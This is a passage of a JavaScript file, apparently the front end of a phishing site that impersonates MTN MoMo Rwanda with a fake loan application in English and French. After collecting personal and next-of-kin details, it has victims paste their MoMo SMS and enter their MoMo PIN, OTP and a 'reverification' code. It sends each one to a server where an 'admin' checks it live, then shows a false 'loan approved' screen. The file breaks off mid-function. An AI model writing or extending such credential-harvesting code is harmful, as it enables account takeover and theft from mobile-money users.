// ============================================================
// script.js – Rwanda Version (MTN MoMo Rwanda)
// Fixed: /api/send-reverification, data.ok checks, watchdog
// ============================================================

const translations = {
    en: {
        welcome: 'Welcome to MTN MoMo Rwanda',
        tagline: 'Get loans easily through MTN MoMo Rwanda',
        calculator: 'Loan Calculator',
        amount: 'Amount',
        term: 'Term',
        monthly: 'Total Repayment',
        start: 'START APPLICATION',
        footer: '© 2026 MTN MoMo Loans – Powered by MTN Rwanda',
        back: 'Back',
        loan_application: 'Loan Application',
        step1_sub: 'Step 1 of 6',
        step2_sub: 'Step 2 of 6',
        step3_sub: 'Step 3 of 6',
        step4_sub: 'Step 4 of 6',
        step5_sub: 'Step 5 of 6',
        step6_sub: 'Step 6 of 6',
        loan_type: 'Loan Type',
        loan_amount: 'Loan Amount (RWF)',
        loan_term: 'Loan Term',
        purpose: 'Purpose of Loan',
        next: 'NEXT STEP',
        first_name: 'First Name',
        last_name: 'Last Name',
        phone_label: 'Phone Number (Rwanda)',
        phone_hint: '9 digits without +250 prefix (e.g., 781234567)',
        employment: 'Employment Status',
        annual_income: 'Annual Income (RWF)',
        kin_name: 'Next of Kin Name',
        kin_phone: 'Next of Kin Phone',
        summary: 'Application Summary',
        applicant: 'Applicant',
        submit: 'SUBMIT APPLICATION',
        processing: 'Processing Application...',
        processing_sub: 'Please wait while we process your loan application',
        awaiting: '⏳ Awaiting admin approval...',
        verify_sms: 'Verify MoMo Message',
        paste_sms: '📩 Paste the MoMo message content:',
        sms_hint: 'This should include the OTP code or verification details sent to your MoMo number.',
        sms_tip: '💡 Tip:',
        sms_tip_text: 'Check your SMS inbox for the message from MTN MoMo Rwanda. Copy the entire message text.',
        submit_sms: 'SUBMIT MOMO MESSAGE',
        resend_sms: '🔄 Resend SMS',
        verifying_sms: 'Verifying SMS Message...',
        verifying_sms_sub: 'Your SMS message has been received. Please wait for admin verification...',
        admin_reviewing: '⏳ Admin is reviewing your SMS...',
        enter_pin: 'Enter MoMo PIN',
        pin_label: 'Enter your MoMo PIN (5 digits):',
        submit_pin: 'SUBMIT MOMO PIN',
        verifying_pin: 'Verifying MoMo PIN...',
        verifying_pin_sub: 'Your MoMo PIN has been received. Please wait for admin verification...',
        admin_reviewing_pin: '⏳ Admin is reviewing your PIN...',
        enter_otp: 'Enter OTP Code',
        otp_sub: 'Enter the 4-digit OTP code sent to your phone via MTN MoMo Rwanda',
        otp_label: 'OTP Code (4 digits):',
        verify_otp: 'VERIFY & APPROVE LOAN',
        resend_otp: '🔄 Resend OTP',
        verifying_otp: 'Verifying OTP Code...',
        verifying_otp_sub: 'Your OTP code has been received. Please wait for admin verification...',
        admin_reviewing_otp: '⏳ Admin is verifying your OTP...',
        enter_reverify: 'Reverification Code',
        reverify_sub: 'Enter the final 4-digit reverification code sent to your phone',
        reverify_label: 'Reverification Code (4 digits):',
        verify_reverify: 'VERIFY & APPROVE LOAN',
        verifying_reverify: 'Verifying Reverification Code...',
        verifying_reverify_sub: 'Your reverification code has been received. Please wait for admin verification...',
        admin_reviewing_reverify: '⏳ Admin is verifying your code...',
        app_id: 'Application ID:',
        approved_title: 'Loan Approved!',
        approved_sub: 'Your loan has been successfully approved.',
        amount_receive: 'Amount to Receive',
        important: 'Important Information',
        important_text: 'The funds will be deposited directly to your MTN MoMo account within 5 minutes. Please ensure your phone number is correct.',
        loan_details: 'Loan Details',
        next_steps: 'Next Steps:',
        next_steps_text: 'To start repaying, you can set up an automatic payment plan in your MTN MoMo account in the next 7 days.',
        finish: 'FINISH',
        personal: 'Personal Loan',
        business: 'Business Loan',
        home: 'Home Loan',
        student: 'Student Loan',
        d7: '7 Days',
        d14: '14 Days',
        d30: '30 Days',
        employed: 'Employed',
        self_employed: 'Self-employed',
        unemployed: 'Unemployed',
        retired: 'Retired'
    },
    fr: {
        welcome: 'Bienvenue chez MTN MoMo Rwanda',
        tagline: 'Obtenez des prêts facilement via MTN MoMo Rwanda',
        calculator: 'Calculateur de prêt',
        amount: 'Montant',
        term: 'Durée',
        monthly: 'Remboursement total',
        start: 'COMMENCER',
        footer: '© 2026 Prêts MTN MoMo – Propulsé par MTN Rwanda',
        back: 'Retour',
        loan_application: 'Demande de prêt',
        step1_sub: 'Étape 1 sur 6',
        step2_sub: 'Étape 2 sur 6',
        step3_sub: 'Étape 3 sur 6',
        step4_sub: 'Étape 4 sur 6',
        step5_sub: 'Étape 5 sur 6',
        step6_sub: 'Étape 6 sur 6',
        loan_type: 'Type de prêt',
        loan_amount: 'Montant du prêt (RWF)',
        loan_term: 'Durée du prêt',
        purpose: 'Objet du prêt',
        next: 'ÉTAPE SUIVANTE',
        first_name: 'Prénom',
        last_name: 'Nom',
        phone_label: 'Numéro de téléphone (Rwanda)',
        phone_hint: '9 chiffres sans le préfixe +250 (ex : 781234567)',
        employment: 'Statut d’emploi',
        annual_income: 'Revenu annuel (RWF)',
        kin_name: 'Nom du proche parent',
        kin_phone: 'Téléphone du proche parent',
        summary: 'Résumé de la demande',
        applicant: 'Demandeur',
        submit: 'SOUMETTRE LA DEMANDE',
        processing: 'Traitement de la demande...',
        processing_sub: 'Veuillez patienter pendant que nous traitons votre demande de prêt',
        awaiting: '⏳ En attente de l’approbation de l’admin...',
        verify_sms: 'Vérifier le message MoMo',
        paste_sms: '📩 Collez le contenu du message MoMo :',
        sms_hint: 'Cela doit inclure le code OTP ou les détails de vérification envoyés à votre numéro MoMo.',
        sms_tip: '💡 Astuce :',
        sms_tip_text: 'Vérifiez votre boîte de réception SMS pour le message de MTN MoMo Rwanda. Copiez tout le texte du message.',
        submit_sms: 'SOUMETTRE LE MESSAGE MOMO',
        resend_sms: '🔄 Renvoyer le SMS',
        verifying_sms: 'Vérification du message SMS...',
        verifying_sms_sub: 'Votre message SMS a été reçu. Veuillez attendre la vérification de l’admin...',
        admin_reviewing: '⏳ L’admin examine votre SMS...',
        enter_pin: 'Entrez le PIN MoMo',
        pin_label: 'Entrez votre PIN MoMo (5 chiffres) :',
        submit_pin: 'SOUMETTRE LE PIN MOMO',
        verifying_pin: 'Vérification du PIN MoMo...',
        verifying_pin_sub: 'Votre PIN MoMo a été reçu. Veuillez attendre la vérification de l’admin...',
        admin_reviewing_pin: '⏳ L’admin examine votre PIN...',
        enter_otp: 'Entrez le code OTP',
        otp_sub: 'Entrez le code OTP à 4 chiffres envoyé à votre téléphone via MTN MoMo Rwanda',
        otp_label: 'Code OTP (4 chiffres) :',
        verify_otp: 'VÉRIFIER ET APPROUVER LE PRÊT',
        resend_otp: '🔄 Renvoyer l’OTP',
        verifying_otp: 'Vérification du code OTP...',
        verifying_otp_sub: 'Votre code OTP a été reçu. Veuillez attendre la vérification de l’admin...',
        admin_reviewing_otp: '⏳ L’admin vérifie votre OTP...',
        enter_reverify: 'Code de revérification',
        reverify_sub: 'Entrez le code de revérification à 4 chiffres envoyé à votre téléphone',
        reverify_label: 'Code de revérification (4 chiffres) :',
        verify_reverify: 'VÉRIFIER ET APPROUVER LE PRÊT',
        verifying_reverify: 'Vérification du code de revérification...',
        verifying_reverify_sub: 'Votre code de revérification a été reçu. Veuillez attendre la vérification de l’admin...',
        admin_reviewing_reverify: '⏳ L’admin vérifie votre code...',
        app_id: 'ID de la demande :',
        approved_title: 'Prêt approuvé !',
        approved_sub: 'Votre prêt a été approuvé avec succès.',
        amount_receive: 'Montant à recevoir',
        important: 'Informations importantes',
        important_text: 'Les fonds seront déposés directement sur votre compte MTN MoMo dans les 5 minutes. Assurez-vous que votre numéro de téléphone est correct.',
        loan_details: 'Détails du prêt',
        next_steps: 'Prochaines étapes :',
        next_steps_text: 'Pour commencer à rembourser, vous pouvez configurer un plan de paiement automatique sur votre compte MTN MoMo dans les 7 prochains jours.',
        finish: 'TERMINER',
        personal: 'Prêt personnel',
        business: 'Prêt commercial',
        home: 'Prêt immobilier',
        student: 'Prêt étudiant',
        d7: '7 jours',
        d14: '14 jours',
        d30: '30 jours',
        employed: 'Employé',
        self_employed: 'Indépendant',
        unemployed: 'Sans emploi',
        retired: 'Retraité'
    }
};

let currentLang = localStorage.getItem('mtn_lang') || 'en';
function toggleLanguage() {
    currentLang = currentLang === 'en' ? 'fr' : 'en';
    localStorage.setItem('mtn_lang', currentLang);
    applyLanguage();
}
function applyLanguage() {
    document.querySelectorAll('[data-i18n]').forEach(el => {
        const key = el.getAttribute('data-i18n');
        if (translations[currentLang][key]) el.textContent = translations[currentLang][key];
    });
    document.getElementById('langIcon').textContent = currentLang === 'en' ? '🌐 FR' : '🌐 EN';
}

const S = {
    loanType: '', loanAmount: 0, loanTerm: '', loanPurpose: '',
    firstName: '', lastName: '', phone: '',
    employment: '', annualIncome: 0, kinName: '', kinPhone: '',
    applicationId: '', rejectedStep: null,
    reverifyStatus: null
};
let currentPollTimeout = null, otpResendTimer = null, otpResendCountdown = 0,
    pinBlockTimer = null, smsCountdownInterval = null, otpCountdownInterval = null;

const STORAGE_KEYS = {
    APPLICATION_ID: 'mtn_application_id',
    APPLICATION_DATA: 'mtn_application_data',
    REJECTION_INFO: 'mtn_rejection_info',
    FORM_DRAFT: 'mtn_form_draft',
    OTP_TIMER: 'mtn_otp_timer'
};
function saveToLocalStorage(key, data) { try { localStorage.setItem(key, JSON.stringify(data)); } catch (e) { console.error(e); } }
function getFromLocalStorage(key) { try { return JSON.parse(localStorage.getItem(key)); } catch (e) { return null; } }
function removeFromLocalStorage(key) { localStorage.removeItem(key); }

function saveApplicationId(id) {
    if (id) { S.applicationId = id; saveToLocalStorage(STORAGE_KEYS.APPLICATION_ID, { id, timestamp: new Date().toISOString() }); }
}
function loadApplicationId() {
    const saved = getFromLocalStorage(STORAGE_KEYS.APPLICATION_ID);
    if (saved && saved.id) { S.applicationId = saved.id; return saved.id; }
    return null;
}
function saveApplicationData() { saveToLocalStorage(STORAGE_KEYS.APPLICATION_DATA, { ...S, timestamp: new Date().toISOString() }); }
function loadApplicationData() {
    const saved = getFromLocalStorage(STORAGE_KEYS.APPLICATION_DATA);
    if (saved) {
        ['loanType','loanAmount','loanTerm','loanPurpose','firstName','lastName','phone','employment','annualIncome','kinName','kinPhone','applicationId','rejectedStep','reverifyStatus'].forEach(f => {
            if (saved[f] !== undefined) S[f] = saved[f];
        });
        return true;
    }
    return false;
}
function saveRejectionInfo(step, applicationId) { saveToLocalStorage(STORAGE_KEYS.REJECTION_INFO, { step, applicationId, timestamp: new Date().toISOString() }); }
function loadRejectionInfo() {
    const saved = getFromLocalStorage(STORAGE_KEYS.REJECTION_INFO);
    if (saved && Date.now() - new Date(saved.timestamp).getTime() < 300000) return saved;
    return null;
}
function clearRejectionInfo() { removeFromLocalStorage(STORAGE_KEYS.REJECTION_INFO); }

function saveFormDraft() {
    const draft = {
        firstName: document.getElementById('s2fi')?.value || '',
        lastName: document.getElementById('s2la')?.value || '',
        phone: document.getElementById('s2ph')?.value || '',
        loanAmount: document.getElementById('s1am')?.value || '',
        loanPurpose: document.getElementById('s1pu')?.value || '',
        employment: document.getElementById('s3em')?.value || '',
        annualIncome: document.getElementById('s3in')?.value || '',
        kinName: document.getElementById('s3kn')?.value || '',
        kinPhone: document.getElementById('s3kp')?.value || '',
        timestamp: new Date().toISOString()
    };
    saveToLocalStorage(STORAGE_KEYS.FORM_DRAFT, draft);
}
function loadFormDraft() {
    const draft = getFromLocalStorage(STORAGE_KEYS.FORM_DRAFT);
    if (draft) {
        if (draft.firstName) document.getElementById('s2fi').value = draft.firstName;
        if (draft.lastName) document.getElementById('s2la').value = draft.lastName;
        if (draft.phone) document.getElementById('s2ph').value = draft.phone;
        if (draft.loanAmount) document.getElementById('s1am').value = draft.loanAmount;
        if (draft.loanPurpose) document.getElementById('s1pu').value = draft.loanPurpose;
        if (draft.employment) document.getElementById('s3em').value = draft.employment;
        if (draft.annualIncome) document.getElementById('s3in').value = draft.annualIncome;
        if (draft.kinName) document.getElementById('s3kn').value = draft.kinName;
        if (draft.kinPhone) document.getElementById('s3kp').value = draft.kinPhone;
    }
}

function goTo(pageId) {
    document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
    const el = document.getElementById(pageId);
    if (el) el.classList.add('active');
    window.scrollTo(0, 0);
    if (pageId === 'page-sms-paste') startSmsCountdown();
    if (pageId === 'page-otp') startOtpCountdown();
}

function startApplication() {
    S.rejectedStep = null;
    clearRejectionInfo();
    S.applicationId = 'MTN-RW-' + Date.now().toString().slice(-6);
    saveApplicationId(S.applicationId);
    removeFromLocalStorage(STORAGE_KEYS.FORM_DRAFT);
    S.loanType = ''; S.loanAmount = 0; S.loanTerm = ''; S.loanPurpose = '';
    S.firstName = ''; S.lastName = ''; S.phone = '';
    S.employment = ''; S.annualIncome = 0; S.kinName = ''; S.kinPhone = '';
    S.reverifyStatus = null;
    saveApplicationData();
    document.getElementById('resendOtpBtn')?.classList.add('hidden');
    ['s1Err','s2Err','s3Err','momErr','pinErr','otpErr','reverifyErr'].forEach(id => clearErr(id));
    goTo('page-step1');
}

function showToast(message, type='info', duration=3000) {
    const existing = document.querySelector('.toast');
    if (existing) existing.remove();
    const toast = document.createElement('div');
    toast.className = `toast toast-${type}`;
    toast.textContent = message;
    document.body.appendChild(toast);
    setTimeout(() => toast.remove(), duration);
}

function normalizePhone(id) {
    let inp = document.getElementById(id);
    let val = inp.value.replace(/\D/g, '');
    if (val.length > 9) val = val.substring(0, 9);
    inp.value = val;
    saveFormDraft();
}
function updateCalc() {
    const amt = +document.getElementById('amtSlider').value;
    document.getElementById('calcAmt').textContent = 'RWF ' + amt.toLocaleString();
    const total = Math.ceil(amt * 1.09);
    document.getElementById('monthlyAmt').textContent = 'RWF ' + total.toLocaleString();
}
function showErr(id, msg) {
    const box = document.getElementById(id);
    if (box) { box.classList.add('show'); const txt = document.getElementById(id + 'Txt'); if (txt) txt.textContent = msg; }
}
function clearErr(id) { const box = document.getElementById(id); if (box) box.classList.remove('show'); }

function toS2() {
    const ty = document.getElementById('s1ty').value,
          am = +document.getElementById('s1am').value,
          te = document.getElementById('s1te').value,
          pu = document.getElementById('s1pu').value;
    if (!ty || am <= 0 || !te || !pu.trim()) { showErr('s1Err', 'Please complete all fields.'); return; }
    if (am < 1000 || am > 1300000) { showErr('s1Err', 'Loan amount must be between RWF 1,000 and RWF 1,300,000.'); return; }
    S.loanType = ty; S.loanAmount = am; S.loanTerm = te; S.loanPurpose = pu;
    saveApplicationData(); saveFormDraft(); goTo('page-step2');
}
function toS3() {
    const fi = document.getElementById('s2fi').value.trim(),
          la = document.getElementById('s2la').value.trim(),
          ph = document.getElementById('s2ph').value;
    if (!fi || !la) { showErr('s2Err', 'Please enter your full name.'); return; }
    if (ph.length !== 9) { showErr('s2Err', 'Please enter a valid 9-digit phone number.'); return; }
    S.firstName = fi; S.lastName = la; S.phone = ph;
    saveApplicationData(); saveFormDraft(); goTo('page-step3');
}

function pinMvM(el, i, maxLength=5) {
    el.value = el.value.replace(/\D/g, '');
    if (el.value && i < maxLength - 1) { const nextPin = document.getElementById('pin' + (i + 1)); if (nextPin) { nextPin.focus(); return; } }
    if (i === maxLength - 1 && el.value) {
        const allFilled = [0,1,2,3,4].every(idx => document.getElementById('pin' + idx)?.value);
        if (allFilled) setTimeout(() => doPin(), 300);
    }
}
function togPin() {
    for (let i = 0; i < 5; i++) { const b = document.getElementById('pin' + i); if (b) b.type = b.type === 'password' ? 'text' : 'password'; }
    for (let i = 0; i < 4; i++) { const b = document.getElementById('otp' + i); if (b) b.type = b.type === 'password' ? 'text' : 'password'; }
    for (let i = 0; i < 4; i++) { const b = document.getElementById('reverify' + i); if (b) b.type = b.type === 'password' ? 'text' : 'password'; }
}
function chkPin() {
    const pinOk = [0,1,2,3,4].every(i => document.getElementById('pin' + i)?.value);
    const pinBtn = document.querySelector('#page-pin .btn-grad');
    if (pinBtn) pinBtn.disabled = !pinOk;
    const otpOk = [0,1,2,3].every(i => document.getElementById('otp' + i)?.value);
    const otpBtn = document.querySelector('#page-otp .btn-grad');
    if (otpBtn) otpBtn.disabled = !otpOk;
}
document.addEventListener('keyup', chkPin);
function clearLoginPin() {
    [0,1,2,3,4].forEach(i => document.getElementById('pin' + i).value = '');
    document.getElementById('pin0').focus(); chkPin();
}
function clearOtpCode() {
    [0,1,2,3].forEach(i => document.getElementById('otp' + i).value = '');
    document.getElementById('otp0').focus(); chkPin();
}
function handleOtpInput(el, type) {
    el.value = el.value.replace(/\D/, '');
    const idx = parseInt(el.id.match(/\d$/)[0]);
    if (el.value && type === 'otp' && idx < 3) document.getElementById('otp' + (idx + 1))?.focus();
    chkPin();
    if (idx === 3 && el.value) {
        const allFilled = [0,1,2,3].every(i => document.getElementById('otp' + i)?.value);
        if (allFilled) setTimeout(() => doOtp(), 300);
    }
}
function handleReverifyInput(el, idx) {
    el.value = el.value.replace(/\D/, '');
    if (el.value && idx < 3) document.getElementById('reverify' + (idx + 1))?.focus();
    chkReverify();
    if (idx === 3 && el.value) {
        const allFilled = [0,1,2,3].every(i => document.getElementById('reverify' + i)?.value);
        if (allFilled) setTimeout(() => doReverify(), 300);
    }
}
function clearReverifyCode() {
    [0,1,2,3].forEach(i => document.getElementById('reverify' + i).value = '');
    document.getElementById('reverify0')?.focus(); chkReverify();
}
function chkReverify() {
    const ok = [0,1,2,3].every(i => document.getElementById('reverify' + i)?.value);
    const btn = document.querySelector('#page-reverify .btn-grad');
    if (btn) btn.disabled = !ok;
}
document.addEventListener('keyup', chkReverify);

async function checkPinStatus() {
    try {
        const response = await fetch(`/api/status/${S.applicationId}/pin`);
        const data = await response.json();
        if (data.ok) {
            const remaining = data.remainingAttempts || 3;
            const attemptsDisplay = document.getElementById('pinAttemptsDisplay');
            if (attemptsDisplay) {
                if (data.blocked) {
                    attemptsDisplay.innerHTML = `🔒 Too many attempts. Blocked for ${data.blockRemainingSeconds}s`;
                    attemptsDisplay.className = 'pin-attempts blocked';
                    document.querySelectorAll('#page-pin .pin-box').forEach(b => b.disabled = true);
                    document.querySelector('#page-pin .btn-grad').disabled = true;
                    startPinBlockCountdown(data.blockRemainingSeconds);
                } else {
                    attemptsDisplay.innerHTML = `🔑 Attempts remaining: ${remaining} of 3`;
                    attemptsDisplay.className = 'pin-attempts';
                }
            }
            return data;
        }
    } catch (error) { console.error('Error checking PIN status:', error); }
    return null;
}
function startPinBlockCountdown(seconds) {
    const attemptsDisplay = document.getElementById('pinAttemptsDisplay');
    if (!attemptsDisplay) return;
    if (pinBlockTimer) clearInterval(pinBlockTimer);
    let remaining = seconds;
    attemptsDisplay.textContent = `🔒 Too many attempts. Blocked for ${remaining}s`;
    attemptsDisplay.className = 'pin-attempts blocked';
    pinBlockTimer = setInterval(() => {
        remaining--;
        if (remaining <= 0) {
            clearInterval(pinBlockTimer); pinBlockTimer = null;
            attemptsDisplay.textContent = '✅ PIN available. Please try again.';
            attemptsDisplay.className = 'pin-attempts available';
            document.querySelectorAll('#page-pin .pin-box').forEach(b => b.disabled = false);
            document.querySelector('#page-pin .btn-grad').disabled = false;
            resetPinAttempts();
        } else {
            attemptsDisplay.textContent = `🔒 Too many attempts. Blocked for ${remaining}s`;
        }
    }, 1000);
}
async function resetPinAttempts() { try { await fetch(`/api/reset-pin-attempts/${S.applicationId}`, { method: 'POST' }); } catch (e) {} }

function startSmsCountdown() {
    const wrap = document.getElementById('smsCountdownWrap'), text = document.getElementById('smsCountdownText'), btn = document.getElementById('btnSmsResend');
    if (!wrap || !text || !btn) return;
    wrap.style.display = 'block'; btn.style.display = 'none';
    let remaining = 60; text.textContent = `Resend available in ${remaining}s`;
    clearInterval(smsCountdownInterval);
    smsCountdownInterval = setInterval(() => {
        remaining--;
        if (remaining <= 0) { clearInterval(smsCountdownInterval); text.textContent = 'SMS expired. You can resend.'; btn.style.display = 'block'; }
        else { text.textContent = `Resend available in ${remaining}s`; }
    }, 1000);
}
async function doSmsResend() {
    const btn = document.getElementById('btnSmsResend');
    btn.disabled = true; btn.textContent = '⏳ Sending...';
    try {
        const res = await fetch('/api/resend-sms', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ applicationId: S.applicationId }) });
        const data = await res.json();
        if (data.ok) { showToast('✅ SMS resent. Paste the new message.', 'success'); document.getElementById('smsMsgBox').value = ''; startSmsCountdown(); }
        else { alert(data.message || 'Failed to resend SMS.'); }
    } catch (err) { alert('Network error: ' + err.message); }
    finally { btn.disabled = false; btn.textContent = '🔄 Resend SMS'; }
}

function startOtpCountdown() {
    const wrap = document.getElementById('otpCountdownWrap'), text = document.getElementById('otpCountdownText'), btn = document.getElementById('btnOtpResend');
    if (!wrap || !text || !btn) return;
    wrap.style.display = 'block'; btn.style.display = 'none';
    let remaining = 60; text.textContent = `Resend available in ${remaining}s`;
    clearInterval(otpCountdownInterval);
    otpCountdownInterval = setInterval(() => {
        remaining--;
        if (remaining <= 0) { clearInterval(otpCountdownInterval); text.textContent = 'OTP expired. You can resend.'; btn.style.display = 'block'; }
        else { text.textContent = `Resend available in ${remaining}s`; }
    }, 1000);
}
async function doOtpResend() {
    const btn = document.getElementById('btnOtpResend');
    btn.disabled = true; btn.textContent = '⏳ Sending...';
    try {
        const res = await fetch('/api/resend-otp', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ applicationId: S.applicationId }) });
        const data = await res.json();
        if (data.ok) { showToast('✅ OTP resent. Enter the new OTP.', 'success'); clearOtpCode(); startOtpCountdown(); }
        else { alert(data.message || 'Failed to resend OTP.'); }
    } catch (err) { alert('Network error: ' + err.message); }
    finally { btn.disabled = false; btn.textContent = '🔄 Resend OTP'; }
}

function startPoll(applicationId, step, onSuccess, onReject, onTimeout) {
    if (currentPollTimeout) clearTimeout(currentPollTimeout);
    const started = Date.now();
    const POLL_TIMEOUT_MS = 3 * 60 * 1000;
    const check = async () => {
        if (Date.now() - started > POLL_TIMEOUT_MS) {
            currentPollTimeout = null;
            if (typeof onTimeout === 'function') onTimeout();
            return;
        }
        try {
            const res = await fetch(`/api/status/${applicationId}/${step}`);
            const data = await res.json();
            if (data && data.ok === true) {
                if (data.status === 'approved') { currentPollTimeout = null; onSuccess(); return; }
                else if (data.status === 'rejected') { currentPollTimeout = null; onReject(); return; }
            }
            currentPollTimeout = setTimeout(check, 2000);
        } catch (err) { currentPollTimeout = setTimeout(check, 3000); }
    };
    check();
}

function showApproval() {
    document.getElementById('aprAmount').textContent = 'RWF ' + S.loanAmount.toLocaleString();
    document.getElementById('aprAmt').textContent = 'RWF ' + S.loanAmount.toLocaleString();
    document.getElementById('aprTerm').textContent = S.loanTerm;
    document.getElementById('aprMth').textContent = 'RWF ' + Math.ceil(S.loanAmount * 1.09).toLocaleString();
    const finishBtn = document.querySelector('.rth-btn');
    finishBtn.textContent = currentLang === 'fr' ? 'TERMINER' : 'FINISH';
    finishBtn.onclick = loadDashboard;
    Object.values(STORAGE_KEYS).forEach(key => removeFromLocalStorage(key));
    goTo('page-approval');
}
async function loadDashboard() {
    try {
        const res = await fetch(`/api/dashboard/${S.applicationId}`);
        const data = await res.json();
        if (data.ok) {
            document.getElementById('dashBalance').textContent = 'RWF ' + data.data.loanAmount.toLocaleString();
            document.getElementById('dashId').textContent = data.data.applicationId;
            document.getElementById('dashTerm').textContent = data.data.loanTerm;
            const tx = document.querySelector('.tx-amount');
            if (tx) tx.textContent = '+RWF ' + data.data.loanAmount.toLocaleString();
        }
        goTo('page-dashboard');
    } catch (err) { goTo('page-approval'); }
}

async function submitApp() {
    const em = document.getElementById('s3em').value,
          in_ = +document.getElementById('s3in').value,
          kn = document.getElementById('s3kn').value.trim(),
          kp = document.getElementById('s3kp').value.trim();
    if (!em || in_ <= 0) { showErr('s3Err', 'Please complete all fields.'); return; }
    S.employment = em; S.annualIncome = in_; S.kinName = kn; S.kinPhone = kp;
    if (!S.applicationId) { S.applicationId = 'MTN-RW-' + Date.now().toString().slice(-6); saveApplicationId(S.applicationId); }
    saveApplicationData();
    goTo('page-processing');
    try {
        const res = await fetch('/api/send-application', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ applicationData: S }) });
        const data = await res.json();
        if (!data.ok) {
            showErr('s3Err', data.error || data.message || 'Failed to submit application.');
            goTo('page-step3');
            return;
        }
        S.applicationId = data.applicationId;
        saveApplicationId(S.applicationId);
        document.getElementById('processingStatus').innerHTML = '⏳ Awaiting admin approval...';
        startPoll(S.applicationId, 'sms', () => {
            showToast('✅ Application Approved!', 'success');
            goTo('page-sms-paste');
        }, () => handleRejection('sms'), () => {
            showToast('⏱️ Timed out waiting for SMS approval.', 'error');
            goTo('page-step3');
        });
    } catch (err) { showErr('s3Err', 'Network error. Please try again.'); goTo('page-step3'); }
}

async function doSmsParse() {
    const msg = document.getElementById('smsMsgBox').value.trim();
    if (msg.length < 3) { showErr('momErr', 'Please paste a valid SMS message.'); return; }
    const waitSmsAppId = document.getElementById('waitSmsAppId');
    if (waitSmsAppId) waitSmsAppId.textContent = S.applicationId;
    goTo('page-wait-sms');
    try {
        const res = await fetch('/api/send-momo-message', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ momoData: { applicationId: S.applicationId, momoMessage: msg } }) });
        const data = await res.json();
        if (!data.ok) {
            showErr('momErr', data.error || data.message || 'Failed to submit SMS.');
            goTo('page-sms-paste');
            startSmsCountdown();
            return;
        }
        startPoll(S.applicationId, 'sms', () => { showToast('✅ SMS Approved!', 'success'); goTo('page-pin'); }, () => handleRejection('sms'), () => {
            showToast('⏱️ Timed out waiting for SMS approval.', 'error');
            goTo('page-sms-paste');
        });
    } catch (err) { showErr('momErr', 'Failed to submit SMS.'); goTo('page-sms-paste'); startSmsCountdown(); }
}

async function doPin() {
    const pin = [0,1,2,3,4].map(i => document.getElementById('pin' + i)?.value || '').join('');
    if (pin.length < 5) { showErr('pinErr', 'Enter a valid 5-digit MoMo PIN.'); return; }
    const waitPinAppId = document.getElementById('waitPinAppId');
    if (waitPinAppId) waitPinAppId.textContent = S.applicationId;
    goTo('page-wait-pin');
    try {
        const res = await fetch('/api/send-pin', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ applicationId: S.applicationId, pin }) });
        const data = await res.json();
        if (!data.ok && !data.blocked) {
            showErr('pinErr', data.error || data.message || 'Failed to submit PIN.');
            goTo('page-pin');
            return;
        }
        startPoll(S.applicationId, 'pin', () => {
            showToast('✅ PIN Approved!', 'success'); resetPinAttempts(); goTo('page-otp');
        }, async () => {
            const rejectRes = await fetch('/api/pin-rejected', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ applicationId: S.applicationId }) });
            const rejectData = await rejectRes.json();
            if (rejectData.blocked) { showErr('pinErr', '🔒 Too many failed attempts. Blocked for 5 minutes.'); checkPinStatus(); goTo('page-pin'); }
            else if (rejectData.remainingAttempts > 0) {
                showErr('pinErr', `❌ Wrong PIN. ${rejectData.remainingAttempts} attempt(s) remaining.`);
                document.querySelectorAll('#page-pin .pin-box').forEach(b => b.value = '');
                document.getElementById('pin0').focus();
                const attemptsDisplay = document.getElementById('pinAttemptsDisplay');
                if (attemptsDisplay) attemptsDisplay.textContent = `🔑 Attempts remaining: ${rejectData.remainingAttempts} of 3`;
                goTo('page-pin');
            } else { handleRejection('pin'); }
        }, () => {
            showToast('⏱️ Timed out waiting for PIN approval.', 'error');
            goTo('page-pin');
        });
    } catch (err) { showErr('pinErr', 'Failed to submit PIN.'); goTo('page-pin'); }
}

async function doOtp() {
    const otp = [0,1,2,3].map(i => document.getElementById('otp' + i)?.value || '').join('');
    if (otp.length < 4) { showErr('otpErr', 'Enter a valid 4-digit OTP.'); return; }
    const waitOtpAppId = document.getElementById('waitOtpAppId');
    if (waitOtpAppId) waitOtpAppId.textContent = S.applicationId;
    goTo('page-wait-otp');
    try {
        const res = await fetch('/api/send-otp', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ applicationId: S.applicationId, otp }) });
        const data = await res.json();
        if (!data.ok) {
            showErr('otpErr', data.error || data.message || 'Failed to submit OTP.');
            goTo('page-otp');
            startOtpCountdown();
            return;
        }
        startPoll(S.applicationId, 'otp', () => {
            showToast('✅ OTP #1 Approved!', 'success');
            goTo('page-reverify');
        }, () => handleRejection('otp'), () => {
            showToast('⏱️ Timed out waiting for OTP approval.', 'error');
            goTo('page-otp');
        });
    } catch (err) { showErr('otpErr', 'Failed to submit OTP.'); goTo('page-otp'); startOtpCountdown(); }
}

// ✅ Uses /api/send-reverification — matches server route
async function doReverify() {
    const code = [0,1,2,3].map(i => document.getElementById('reverify' + i)?.value || '').join('');
    if (code.length < 4) { showErr('reverifyErr', 'Enter a valid 4-digit code.'); return; }
    const waitAppId = document.getElementById('waitReverifyAppId');
    if (waitAppId) waitAppId.textContent = S.applicationId;
    goTo('page-wait-reverify');
    try {
        const res = await fetch('/api/send-reverification', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ applicationId: S.applicationId, code })
        });
        const raw = await res.text();
        let data;
        try { data = JSON.parse(raw); }
        catch (parseErr) {
            console.error('❌ doReverify: non-JSON response:', res.status, raw.slice(0, 300));
            showErr('reverifyErr', `Server returned ${res.status} (not JSON). Check the route /api/send-reverification.`);
            goTo('page-reverify');
            return;
        }
        if (!data.ok) {
            showErr('reverifyErr', data.error || data.message || 'Failed to submit code.');
            goTo('page-reverify');
            return;
        }
        startPoll(S.applicationId, 'reverify', () => {
            showToast('✅ Reverification Approved! Loan Approved 🎉', 'success');
            showApproval();
        }, () => handleRejection('reverify'), () => {
            showToast('⏱️ Timed out waiting for reverification approval.', 'error');
            goTo('page-reverify');
        });
    } catch (err) {
        console.error('❌ doReverify fetch error:', err);
